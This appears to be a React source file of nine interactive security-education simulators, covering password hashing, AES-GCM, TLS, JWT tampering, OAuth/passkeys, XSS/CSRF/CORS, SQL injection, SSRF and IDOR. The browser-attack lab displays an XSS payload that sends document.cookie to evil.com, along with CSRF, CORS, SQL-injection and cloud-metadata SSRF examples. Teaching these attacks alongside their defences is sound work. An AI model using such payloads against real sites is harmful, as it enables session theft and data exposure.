import {useState} from 'react'
import {KeyRound, Lock, ShieldAlert, ShieldCheck, SkipForward} from 'lucide-react'
import {RichText} from '../architecture/RichText'

/* ── 1. Password Hashing & Salting Lab ─────────────────────────────────────── */
function HashPasswordSim() {
  const [algo, setAlgo] = useState<'sha256' | 'argon2id'>('sha256')
  const [salted, setSalted] = useState(false)

  const aliceHash = algo === 'sha256'
    ? (salted ? 'sha256(a91f:sunshine123) → 8c4e...d91a' : 'sha256(sunshine123) → 4b22...77f0')
    : '$argon2id$v=19$m=65536,t=3,p=1$s9xK2mQ...$R4p9vL...'
  const bobHash = algo === 'sha256'
    ? (salted ? 'sha256(7e04:sunshine123) → 19a7...c3e2' : 'sha256(sunshine123) → 4b22...77f0')
    : '$argon2id$v=19$m=65536,t=3,p=1$b7Pq8nT...$W8k2xM...'

  const identical = algo === 'sha256' && !salted
  const gpuSpeed = algo === 'sha256' ? '50,000,000,000 / sec' : '~60 / sec (RAM-bound)'
  const crackTime = algo === 'sha256' ? (salted ? 'Minutes (GPU rig)' : '0.01 sec (Rainbow table)') : 'Centuries (infeasible)'

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>Password Storage &amp; Cracking Speed Simulator</strong>
      <span>Both Alice and Bob chose the same password <code>sunshine123</code>. Compare unsalted SHA-256 vs. Argon2id.</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={algo === 'sha256' && !salted} onClick={() => { setAlgo('sha256'); setSalted(false) }}>Unsalted SHA-256 (Broken)</button>
      <button aria-pressed={algo === 'sha256' && salted} onClick={() => { setAlgo('sha256'); setSalted(true) }}>Salted SHA-256 (Still Fast)</button>
      <button aria-pressed={algo === 'argon2id'} onClick={() => { setAlgo('argon2id'); setSalted(true) }}>Argon2id + Random Salt (Safe)</button>
    </div>
    <div className="arch-sim-metrics">
      <div><span>Alice’s Stored Digest</span><strong>{aliceHash}</strong></div>
      <div><span>Bob’s Stored Digest</span><strong>{bobHash}</strong></div>
    </div>
    <div className="arch-sim-metrics">
      <div><span>Identical Hashes?</span><strong>{identical ? 'YES (Leaks shared password!)' : 'NO (Unique per-user salt)'}</strong></div>
      <div><span>8× RTX GPU Throughput</span><strong>{gpuSpeed}</strong></div>
      <div><span>Estimated Crack Time</span><strong>{crackTime}</strong></div>
    </div>
    <p className="arch-sim-note"><RichText text={
      algo === 'argon2id'
        ? 'Argon2id forces 64 MiB of RAM per guess AND encodes a fresh 16-byte salt automatically—defeating both rainbow tables and GPU farms.'
        : salted
          ? 'Salting stops rainbow tables and hides duplicate passwords, but SHA-256 is still blazingly fast on GPUs—use Argon2id for passwords!'
          : 'Danger: identical passwords hash to the exact same bytes (`4b22...77f0`), and an attacker can crack millions of rows simultaneously.'
    }/></p>
  </div>
}

/* ── 2. AES-256-GCM AEAD & Nonce Reuse Lab ─────────────────────────────────── */
function EncryptionSim() {
  const [scenario, setScenario] = useState<'fresh' | 'tampered' | 'reused'>('fresh')

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>AES-256-GCM Authenticated Encryption (AEAD) Lab</strong>
      <span>Inspect what happens with a fresh nonce, a 1-bit ciphertext tamper, or a reused nonce.</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={scenario === 'fresh'} onClick={() => setScenario('fresh')}>Fresh Nonce + Valid Tag</button>
      <button aria-pressed={scenario === 'tampered'} onClick={() => setScenario('tampered')}>Flip 1 Bit in Ciphertext</button>
      <button aria-pressed={scenario === 'reused'} onClick={() => setScenario('reused')}>Reuse Same Nonce Twice</button>
    </div>
    <div className="arch-sim-metrics">
      <div><span>Nonce (96-bit)</span><strong>{scenario === 'reused' ? 'a4f901c28b11 (DUPLICATE!)' : 'a4f901c28b11 (Unique)'}</strong></div>
      <div><span>GCM Auth Tag (128-bit)</span><strong>{scenario === 'tampered' ? 'MISMATCH → Decryption Aborted' : scenario === 'reused' ? 'GHASH Key Leaked!' : 'Verified OK'}</strong></div>
      <div><span>Security Outcome</span><strong>{scenario === 'fresh' ? 'Confidential + Authentic' : scenario === 'tampered' ? 'Tampering Blocked!' : 'TOTAL BREAK (C1 ⊕ C2 = P1 ⊕ P2)'}</strong></div>
    </div>
    <p className="arch-sim-note"><RichText text={
      scenario === 'fresh'
        ? 'With a fresh 96-bit CSPRNG nonce and AAD bound to the record ID, AES-256-GCM guarantees both secrecy and tamper detection.'
        : scenario === 'tampered'
          ? 'AEAD win: flipping even a single bit in the ciphertext, nonce, or AAD causes `decipher.final()` to throw before returning any corrupted plaintext.'
          : 'Catastrophe: reusing a nonce under the same key repeats the keystream—XORing two ciphertexts cancels the key and lets attackers forge valid tags!'
    }/></p>
  </div>
}

/* ── 3. TLS 1.3 1-RTT Handshake Stepper ────────────────────────────────────── */
function TlsHandshakeSim() {
  const [step, setStep] = useState(0)
  const [attack, setAttack] = useState<'none' | 'mitm' | 'keytheft'>('none')
  const steps = [
    {title: '1. ClientHello + Ephemeral KeyShare', who: 'Browser → Server', detail: 'Sends TLS 1.3 cipher list + fresh X25519 ephemeral public key in the very first packet.'},
    {title: '2. ServerHello + X.509 Cert + Signature', who: 'Server → Browser', detail: 'Replies with its ephemeral key share, certificate chain signed by a trusted CA, and handshake signature.'},
    {title: '3. Verify Chain & Derive Session Keys', who: 'Browser (Local)', detail: 'Validates CA signature, expiry, and exact hostname SAN; both sides derive identical AES-256-GCM session keys.'},
    {title: '4. Encrypted HTTP/2 Request & Response', who: 'Both Ways (1-RTT)', detail: 'Application data flows encrypted with AEAD. Ephemeral handshake secrets are wiped when the socket closes.'},
  ]
  const cur = steps[step]

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>TLS 1.3 Handshake &amp; Threat Simulator</strong>
      <span>Step through the 1-RTT handshake, then simulate an active MITM or future server-key theft.</span>
    </div>
    <div className="arch-sim-controls">
      <button onClick={() => setStep(s => (s + 1) % steps.length)}><SkipForward size={14}/> Next Flight ({step + 1}/4)</button>
      <button aria-pressed={attack === 'none'} onClick={() => setAttack('none')}>Normal HTTPS</button>
      <button aria-pressed={attack === 'mitm'} onClick={() => setAttack('mitm')}>Attack: Fake MITM Cert</button>
      <button aria-pressed={attack === 'keytheft'} onClick={() => setAttack('keytheft')}>Attack: Steal Cert Key Next Year</button>
    </div>
    <div className="arch-sim-metrics">
      <div><span>Current Flight</span><strong>{cur.title}</strong></div>
      <div><span>Direction</span><strong>{cur.who}</strong></div>
      <div><span>Protection Status</span><strong>{attack === 'mitm' ? 'BLOCKED at Step 3 (Untrusted CA / SAN mismatch)' : attack === 'keytheft' ? 'SAFE (Forward Secrecy ECDHE)' : 'Encrypted + Verified'}</strong></div>
    </div>
    <p className="arch-sim-note"><RichText text={
      attack === 'mitm'
        ? 'Unless you dangerously disabled `rejectUnauthorized`, the browser immediately aborts the connection before sending a single cookie or password because the attacker’s certificate isn’t signed by a trusted CA for that exact domain.'
        : attack === 'keytheft'
          ? 'Because TLS 1.3 mandates ephemeral ECDHE key exchange, stealing the server’s long-term certificate private key later CANNOT decrypt recorded past traffic!'
          : cur.detail
    }/></p>
  </div>
}

/* ── 4. JWT & Secure Cookie Inspector ──────────────────────────────────────── */
function JwtCookieSim() {
  const [role, setRole] = useState<'user' | 'admin'>('user')
  const [algNone, setAlgNone] = useState(false)
  const [httpOnly, setHttpOnly] = useState(true)

  const tampered = role === 'admin' || algNone
  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>JWT Signature &amp; Cookie Flag Inspector</strong>
      <span>Try tampering with the Base64 payload or switching <code>alg</code> to <code>none</code>, and toggle <code>HttpOnly</code>.</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={role === 'user' && !algNone} onClick={() => { setRole('user'); setAlgNone(false) }}>Valid Token (role: user)</button>
      <button aria-pressed={role === 'admin' && !algNone} onClick={() => { setRole('admin'); setAlgNone(false) }}>Tamper Payload → admin</button>
      <button aria-pressed={algNone} onClick={() => { setRole('admin'); setAlgNone(true) }}>Try alg: "none" Bypass</button>
      <button aria-pressed={httpOnly} onClick={() => setHttpOnly(v => !v)}>HttpOnly: {httpOnly ? 'ON' : 'OFF'}</button>
    </div>
    <pre className="study-code"><code>{`Header:  ${JSON.stringify({alg: algNone ? 'none' : 'EdDSA', typ: 'JWT'})}
Payload: ${JSON.stringify({sub: 'usr_42', role, exp: 1797500000})}
Sig:     ${algNone ? '(empty — stripped!)' : '8fK2...9aQ1 (signed for role:"user")'}`}</code></pre>
    <div className="arch-sim-metrics">
      <div><span>Strict jwtVerify({`{algorithms:['EdDSA']}`})</span><strong>{tampered ? '401 REJECTED (Invalid signature / alg)' : '200 VERIFIED'}</strong></div>
      <div><span>Unsafe jwt.decode()</span><strong>{tampered ? 'PWNED! Accepts forged admin!' : '200 OK'}</strong></div>
      <div><span>XSS reads document.cookie?</span><strong>{httpOnly ? 'Blocked (HttpOnly ON)' : 'EXPOSED (Token stolen!)'}</strong></div>
    </div>
  </div>
}

/* ── 5. OAuth 2.1 PKCE & Passkey Origin Binding Lab ────────────────────────── */
function PkcePasskeySim() {
  const [mode, setMode] = useState<'pkce' | 'passkey'>('pkce')
  const [attackerCode, setAttackerCode] = useState(false)
  const [domain, setDomain] = useState<'real' | 'phish'>('real')

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>{mode === 'pkce' ? 'OAuth 2.1 Authorization Code + PKCE Simulator' : 'Passkey (WebAuthn) Origin Binding Simulator'}</strong>
      <span>{mode === 'pkce' ? 'See why intercepting an OAuth code fails without the client’s secret code_verifier.' : 'Compare a real domain vs. a convincing phishing domain.'}</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={mode === 'pkce'} onClick={() => setMode('pkce')}>OAuth 2.1 + PKCE</button>
      <button aria-pressed={mode === 'passkey'} onClick={() => setMode('passkey')}>Passkey Origin Check</button>
      {mode === 'pkce' ? (
        <button aria-pressed={attackerCode} onClick={() => setAttackerCode(v => !v)}>
          {attackerCode ? 'Switch to Real Client' : 'Simulate Stolen Auth Code'}
        </button>
      ) : (
        <button aria-pressed={domain === 'phish'} onClick={() => setDomain(d => d === 'real' ? 'phish' : 'real')}>
          {domain === 'real' ? 'Visit Phishing Site (githuh.com)' : 'Visit Real Site (github.com)'}
        </button>
      )}
    </div>
    {mode === 'pkce' ? (
      <div className="arch-sim-metrics">
        <div><span>Submitted Auth Code</span><strong>ac_98f21b (intercepted)</strong></div>
        <div><span>code_verifier</span><strong>{attackerCode ? 'UNKNOWN / WRONG' : 'Matches SHA256(challenge) ✓'}</strong></div>
        <div><span>Token Endpoint Result</span><strong>{attackerCode ? '400 INVALID_GRANT (Blocked!)' : '200 Access + ID Tokens Issued'}</strong></div>
      </div>
    ) : (
      <div className="arch-sim-metrics">
        <div><span>Browser Page Origin</span><strong>{domain === 'real' ? 'https://github.com' : 'https://githuh.com (Phishing!)'}</strong></div>
        <div><span>Registered Credential rpId</span><strong>github.com</strong></div>
        <div><span>Browser Passkey Prompt</span><strong>{domain === 'real' ? 'Signs Challenge → Logged In' : 'NO MATCHING PASSKEY (Attack Dead!)'}</strong></div>
      </div>
    )}
    <p className="arch-sim-note"><RichText text={
      mode === 'pkce'
        ? (attackerCode ? 'Even though the attacker captured the redirect code, they never saw `code_verifier`, so the authorization server rejects the swap.' : 'The real client proves it started the login by presenting `code_verifier`, whose SHA-256 equals the initial `code_challenge`.')
        : (domain === 'phish' ? 'Unlike a password or 6-digit OTP that a tricked human might type into `githuh.com`, the browser checks the cryptographic origin and refuses to sign!' : 'Exact origin match (`github.com`): Touch ID / Face ID signs the single-use server challenge locally.')
    }/></p>
  </div>
}

/* ── 6. Browser Attack vs. Defense Lab (XSS / CSRF / CORS) ─────────────────── */
function BrowserDefenseSim() {
  const [attack, setAttack] = useState<'xss' | 'csrf' | 'cors'>('xss')
  const [defended, setDefended] = useState(true)

  const map = {
    xss: {
      payload: '<img src=x onerror="fetch(\'https://evil.com?d=\'+document.cookie)">',
      defense: 'Auto-Escaping + Strict Nonce CSP',
      unsafe: 'Script executes inside your origin—steals non-HttpOnly tokens and performs actions as the victim!',
      safe: 'HTML rendered as harmless text AND strict CSP (`script-src \'nonce-...\'`) blocks inline event handlers.',
    },
    csrf: {
      payload: '<form action="https://bank.com/transfer" method="POST"><input name="to" value="attacker"></form>',
      defense: 'SameSite=Lax Cookie + CSRF Token',
      unsafe: 'Browser attaches victim’s session cookie automatically and transfers funds without consent!',
      safe: 'Browser withholds `SameSite=Lax` cookie on cross-site POST AND server rejects missing CSRF token (403).',
    },
    cors: {
      payload: 'fetch("https://api.bank.com/me", { credentials: "include" }) from https://evil.com',
      defense: 'Exact Origin Allowlist (No Reflection)',
      unsafe: 'Server echoed `Access-Control-Allow-Origin: https://evil.com` + `Credentials: true`—attacker reads full private JSON!',
      safe: 'Origin not in allowlist → browser blocks evil.com JavaScript from reading the response.',
    },
  }[attack]

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>Browser Attack vs. Defense Simulator (XSS · CSRF · CORS)</strong>
      <span>Pick an attack payload and flip defenses ON/OFF to see what the browser permits or blocks.</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={attack === 'xss'} onClick={() => setAttack('xss')}>XSS Payload</button>
      <button aria-pressed={attack === 'csrf'} onClick={() => setAttack('csrf')}>CSRF Form</button>
      <button aria-pressed={attack === 'cors'} onClick={() => setAttack('cors')}>Evil CORS Read</button>
      <button aria-pressed={defended} onClick={() => setDefended(v => !v)}>Defense: {defended ? 'HARDENED' : 'VULNERABLE'}</button>
    </div>
    <pre className="study-code"><code>{map.payload}</code></pre>
    <div className="arch-sim-metrics">
      <div><span>Active Defense</span><strong>{defended ? map.defense : 'NONE (Misconfigured)'}</strong></div>
      <div><span>Outcome</span><strong>{defended ? 'ATTACK BLOCKED ✓' : 'COMPROMISED ✗'}</strong></div>
    </div>
    <p className="arch-sim-note"><RichText text={defended ? map.safe : map.unsafe}/></p>
  </div>
}

/* ── 7. SQL Injection & SSRF Guard Simulator ───────────────────────────────── */
function InjectionSsrfSim() {
  const [mode, setMode] = useState<'sqli' | 'ssrf'>('sqli')
  const [safe, setSafe] = useState(true)
  const [ssrfUrl, setSsrfUrl] = useState('http://169.254.169.254/latest/meta-data/')

  const isBlocked = ssrfUrl.includes('169.254.') || ssrfUrl.includes('127.0.0.1') || ssrfUrl.includes('localhost')

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>{mode === 'sqli' ? 'SQL Injection AST Separation Lab' : 'Outbound SSRF IP-Guard Lab'}</strong>
      <span><RichText text={mode === 'sqli' ? 'Watch `\' OR \'1\'=\'1` rewrite a concatenated query vs. stay harmlessly bound as data.' : 'Test public vs. internal/cloud-metadata URLs against a resolved-IP guard.'}/></span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={mode === 'sqli'} onClick={() => setMode('sqli')}>SQL Injection</button>
      <button aria-pressed={mode === 'ssrf'} onClick={() => setMode('ssrf')}>Cloud SSRF</button>
      {mode === 'sqli' ? (
        <button aria-pressed={safe} onClick={() => setSafe(v => !v)}>{safe ? 'Mode: Parameterized ($1)' : 'Mode: String Concat (Unsafe)'}</button>
      ) : (
        <>
          <button aria-pressed={ssrfUrl.includes('169.254')} onClick={() => setSsrfUrl('http://169.254.169.254/latest/meta-data/')}>AWS Metadata IP</button>
          <button aria-pressed={ssrfUrl.includes('127.0.0.1')} onClick={() => setSsrfUrl('http://127.0.0.1:6379/')}>Internal Redis</button>
          <button aria-pressed={ssrfUrl.includes('example.com')} onClick={() => setSsrfUrl('https://cdn.example.com/logo.png')}>Public CDN URL</button>
        </>
      )}
    </div>
    {mode === 'sqli' ? (
      <>
        <pre className="study-code"><code>{safe
          ? `SQL Template: SELECT id, email FROM users WHERE email = $1\nBound Param : $1 = "' OR '1'='1"   <-- strictly literal string data`
          : `Executed SQL: SELECT id, email FROM users WHERE email = '' OR '1'='1'\n                                                       ^^^^^^^^ ALWAYS TRUE!`}</code></pre>
        <p className="arch-sim-note"><RichText text={
          safe
            ? 'Safe: the DB compiles the AST first, searches for a literal user whose email is `\' OR \'1\'=\'1`, finds 0 rows, and leaks nothing.'
            : 'DANGER: string concatenation lets user input break out of quotes and inject `OR \'1\'=\'1`, dumping every single user row in the table!'
        }/></p>
      </>
    ) : (
      <>
        <div className="arch-sim-metrics">
          <div><span>Target URL</span><strong>{ssrfUrl}</strong></div>
          <div><span>Resolved IP Class</span><strong>{isBlocked ? 'Link-Local / Loopback (PRIVATE)' : '93.184.216.34 (PUBLIC)'}</strong></div>
          <div><span>Egress Guard</span><strong>{isBlocked ? 'BLOCKED (403 SSRF Guard)' : 'ALLOWED (Pinned IP)'}</strong></div>
        </div>
        <p className="arch-sim-note"><RichText text={
          isBlocked
            ? 'Blocked! Always resolve DNS, reject RFC1918/loopback/169.254.169.254 ranges, pin the resolved IP, and enable cloud IMDSv2.'
            : 'Public routable IP allowed cleanly with `redirect: "manual"` so a 302 cannot bounce internally.'
        }/></p>
      </>
    )}
  </div>
}

/* ── 8. IDOR / BOLA Tenant Authorization Matrix ────────────────────────────── */
function IdorAuthzSim() {
  const [caller, setCaller] = useState<'alice' | 'bob' | 'admin'>('bob')
  const [scoped, setScoped] = useState(true)

  const allowed = caller === 'alice' || caller === 'admin' || !scoped
  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>IDOR / BOLA API Authorization Simulator</strong>
      <span>Target resource: <code>GET /api/invoices/inv_902</code> (Owner: <strong>Alice · Org A</strong>).</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={caller === 'alice'} onClick={() => setCaller('alice')}>Caller: Alice (Org A)</button>
      <button aria-pressed={caller === 'bob'} onClick={() => setCaller('bob')}>Caller: Bob (Org B)</button>
      <button aria-pressed={caller === 'admin'} onClick={() => setCaller('admin')}>Caller: Org A Admin</button>
      <button aria-pressed={scoped} onClick={() => setScoped(v => !v)}>Tenant WHERE Check: {scoped ? 'ON' : 'OFF'}</button>
    </div>
    <pre className="study-code"><code>{scoped
      ? `SELECT * FROM invoices WHERE id = 'inv_902' AND org_id = '${caller === 'bob' ? 'org_B' : 'org_A'}'`
      : `SELECT * FROM invoices WHERE id = 'inv_902'  -- BUG: only checked isLoggedIn!`}</code></pre>
    <div className="arch-sim-metrics">
      <div><span>AuthN (Logged In?)</span><strong>Yes ({caller})</strong></div>
      <div><span>AuthZ (Owns Org A?)</span><strong>{caller === 'bob' ? 'NO (Cross-Tenant!)' : 'YES'}</strong></div>
      <div><span>HTTP Response</span><strong>{allowed ? (caller === 'bob' ? '200 DATA LEAK (IDOR!)' : '200 OK (Authorized)') : '404 Not Found (Blocked ✓)'}</strong></div>
    </div>
  </div>
}

/* ── 9. HTTP Security Headers Auditor ──────────────────────────────────────── */
function HeadersAuditSim() {
  const [hsts, setHsts] = useState(true)
  const [csp, setCsp] = useState(true)
  const [nosniff, setNosniff] = useState(true)
  const [frame, setFrame] = useState(true)
  const [refPol, setRefPol] = useState(true)

  const score = [hsts, csp, nosniff, frame, refPol].filter(Boolean).length
  const grade = score === 5 ? 'A+' : score === 4 ? 'A' : score === 3 ? 'B' : score === 2 ? 'C' : score === 1 ? 'D' : 'F'

  return <div className="arch-sim">
    <div className="arch-sim-head">
      <strong>Production HTTP Security Headers Auditor</strong>
      <span>Toggle each defense-in-depth response header and see your security grade and exact coverage.</span>
    </div>
    <div className="arch-sim-controls">
      <button aria-pressed={hsts} onClick={() => setHsts(v => !v)}>HSTS: {hsts ? 'ON' : 'OFF'}</button>
      <button aria-pressed={csp} onClick={() => setCsp(v => !v)}>Strict CSP: {csp ? 'ON' : 'OFF'}</button>
      <button aria-pressed={nosniff} onClick={() => setNosniff(v => !v)}>nosniff: {nosniff ? 'ON' : 'OFF'}</button>
      <button aria-pressed={frame} onClick={() => setFrame(v => !v)}>frame-ancestors: {frame ? 'ON' : 'OFF'}</button>
      <button aria-pressed={refPol} onClick={() => setRefPol(v => !v)}>Referrer-Policy: {refPol ? 'ON' : 'OFF'}</button>
    </div>
    <div className="arch-sim-metrics">
      <div><span>Security Grade</span><strong>{grade} ({score}/5 headers)</strong></div>
      <div><span>Missing Defenses</span><strong>{score === 5 ? 'None — hardened!' : [!hsts && 'SSL-Strip', !csp && 'XSS', !nosniff && 'MIME-Sniff', !frame && 'Clickjacking', !refPol && 'URL Token Leak'].filter(Boolean).join(', ')}</strong></div>
    </div>
    <pre className="study-code"><code>{[
      hsts && 'Strict-Transport-Security: max-age=63072000; includeSubDomains; preload',
      csp && "Content-Security-Policy: default-src 'self'; script-src 'nonce-…' 'strict-dynamic'; object-src 'none'",
      nosniff && 'X-Content-Type-Options: nosniff',
      frame && "Content-Security-Policy: frame-ancestors 'none'",
      refPol && 'Referrer-Policy: strict-origin-when-cross-origin',
    ].filter(Boolean).join('\n') || '# Warning: no browser security headers enabled!'}</code></pre>
  </div>
}

export function SecurityLab({id}: {id: string}) {
  switch (id) {
    case 'hashing-passwords-hmac': return <HashPasswordSim/>
    case 'encryption-aes-rsa': return <EncryptionSim/>
    case 'https-tls-certificates': return <TlsHandshakeSim/>
    case 'sessions-cookies-jwt': return <JwtCookieSim/>
    case 'oauth2-oidc-passkeys': return <PkcePasskeySim/>
    case 'xss-csrf-cors-csp': return <BrowserDefenseSim/>
    case 'injection-sqli-ssrf': return <InjectionSsrfSim/>
    case 'authz-idor-rate-limits': return <IdorAuthzSim/>
    case 'secrets-supply-chain-headers': return <HeadersAuditSim/>
    default: return <HashPasswordSim/>
  }
}

export function SecuritySummaryBanner() {
  return <div className="arch-compare-cards">
    <div className="arch-mini-card">
      <Lock size={20}/>
      <strong>Modern Cryptography</strong>
      <p>Argon2id passwords, AES-256-GCM AEAD, Ed25519 signatures, and 1-RTT TLS 1.3 forward secrecy.</p>
    </div>
    <div className="arch-mini-card">
      <KeyRound size={20}/>
      <strong>Auth &amp; Browser Isolation</strong>
      <p>HttpOnly cookies, OAuth 2.1 + PKCE, phishing-proof Passkeys, strict nonce CSP, and safe CORS.</p>
    </div>
    <div className="arch-mini-card">
      <ShieldAlert size={20}/>
      <strong>Attack-vs-Defense Labs</strong>
      <p>Test SQLi, SSRF, IDOR/BOLA, JWT tampering, and nonce reuse safely in 9 interactive labs.</p>
    </div>
    <div className="arch-mini-card">
      <ShieldCheck size={20}/>
      <strong>Production Hardening</strong>
      <p>Tenant RLS, keyless OIDC CI deploys, SHA-pinned actions, and A+ HTTP security headers.</p>
    </div>
  </div>
}
